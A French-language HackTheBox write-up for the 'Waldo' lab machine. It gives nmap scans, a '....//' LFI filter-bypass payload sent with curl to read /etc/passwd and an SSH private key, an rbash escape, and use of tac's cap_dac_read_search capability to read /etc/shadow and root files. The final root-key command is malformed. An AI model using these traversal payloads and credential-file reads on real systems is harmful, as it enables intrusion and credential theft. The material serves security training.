---
description: >-
  Waldo HackTheBox Medium Linux machine writeup covering LFI (local file inclusion) - Filter Bypass, Obtaining a user's SSH private key through the LFI, Escaping from a container, and Restricted Shell Bypass, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Waldo HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Waldo" %}

{% hint style="warning" %}
**Skills:**

* LFI (Local File Inclusion) - Filter Bypass
* Obtaining a user's SSH private key through the LFI
* Escaping from a container
* Restricted Shell Bypass
* Abusing Capabilities (cap\_dac\_read\_search+ei) \[Privilege Escalation]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2836).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2837).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.87 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2838).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap 22,80:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 10.10.10.87 -oN targeted 
```

<figure><img src="../../../.gitbook/assets/image (2839).png" alt=""><figcaption></figcaption></figure>

## Exploitation du Port 80

<figure><img src="../../../.gitbook/assets/image (2840).png" alt=""><figcaption></figcaption></figure>

#### Interception avec BurpSuite

Nous analysons les requêtes et identifions une vulnérabilité **LFI** (Local File Inclusion).

<figure><img src="../../../.gitbook/assets/image (2841).png" alt=""><figcaption></figcaption></figure>

### Test LFI basique

Nous essayons d’accéder à `/etc/passwd` :

```
../../../../etc/passwd
```

Cela ne fonctionne pas.

<figure><img src="../../../.gitbook/assets/image (2842).png" alt=""><figcaption></figcaption></figure>

### Contournement du filtre LFI

Nous testons un contournement avec

```
....//....//../....//..//....//etc/passwd
```

Ce contournement fonctionne, et nous pouvons maintenant lister le fichier `/etc/passwd`.

<figure><img src="../../../.gitbook/assets/image (2843).png" alt=""><figcaption></figcaption></figure>

#### Extraction du fichier avec Curl

Nous utilisons `curl` pour récupérer le fichier via l'endpoint vulnérable :

{% code overflow="wrap" %}
```bash
curl -s -X POST http://10.10.10.87/fileRead.php -d "file=....//....//../....//..//....//etc/passwd" | jq -r '.file'
```
{% endcode %}

Nous trouvons l’utilisateur **nobody**.

<figure><img src="../../../.gitbook/assets/image (2844).png" alt=""><figcaption></figcaption></figure>

### Accès au répertoire `.ssh` de nobody

Nous interceptons la requête de la page `list.html` et constatons que la variable `path` est utilisée pour récupérer les fichiers.

<figure><img src="../../../.gitbook/assets/image (2845).png" alt=""><figcaption></figcaption></figure>

Nous explorons le répertoire home de `nobody` :

```
....//....//../....//..//....//home/nobody/.ssh/
```

<figure><img src="../../../.gitbook/assets/image (2846).png" alt=""><figcaption></figcaption></figure>

Nous trouvons un fichier `.monitor`.

#### Extraction de la clé privée SSH

{% code overflow="wrap" %}
```bash
curl -s -X POST http://10.10.10.87/fileRead.php -d "file=....//....//../....//..//....//home/nobody/.ssh/.monitor" | jq -r '.file'
```
{% endcode %}

Nous récupérons une clé privée.

<figure><img src="../../../.gitbook/assets/image (2847).png" alt=""><figcaption></figcaption></figure>

#### Connexion SSH à nobody

Nous nous connectons avec la clé récupérée :

```bash
ssh nobody@10.10.10.87 -i id_rsa
```

<figure><img src="../../../.gitbook/assets/image (2848).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2849).png" alt="" width="499"><figcaption></figcaption></figure>

## Pivoting User operator

Nous identifions un utilisateur `operator`

<figure><img src="../../../.gitbook/assets/image (2850).png" alt=""><figcaption></figcaption></figure>

Nous trouvons un fichier `authorized_keys` appartenant à `monitor`.

<figure><img src="../../../.gitbook/assets/image (2851).png" alt=""><figcaption></figcaption></figure>

#### Connexion SSH à monitor

```bash
ssh monitor@127.0.0.1 -i .monitor
```

Nous nous retrouvons dans un shell restreint (`rbash`).

<figure><img src="../../../.gitbook/assets/image (2852).png" alt=""><figcaption></figcaption></figure>

### Contournement du shell restreint

Nous lançons une session SSH en spécifiant `bash` :

```bash
ssh monitor@127.0.0.1 -i .monitor "bash --noprofile"
```

<figure><img src="../../../.gitbook/assets/image (2853).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### Capabilities- Tac

Nous listons les fichiers avec des capacités spécifiques :

```bash
getcap -r / 2>/dev/null
```

Nous identifions que **tac** dispose de la capacité `cap_dac_read_search+ei` :

<figure><img src="../../../.gitbook/assets/image (2854).png" alt=""><figcaption></figcaption></figure>

#### Exploitation de tac pour lire les fichiers protégés

La commande `tac` (inverse de `cat`) nous permet de lire les fichiers en inversant leur contenu.

```bash
tac /etc/shadow
```

<figure><img src="../../../.gitbook/assets/image (2855).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

**Lecture du flag root.txt**

```bash
tac /root/root.txt | tac
```

<figure><img src="../../../.gitbook/assets/image (2857).png" alt="" width="545"><figcaption></figcaption></figure>

**Récupération de la clé SSH root**

```bash
/usr/bin/tac | /root/.ssh/id_rsa | /usr/bin/tac
```

<figure><img src="../../../.gitbook/assets/image (2856).png" alt="" width="399"><figcaption></figcaption></figure>
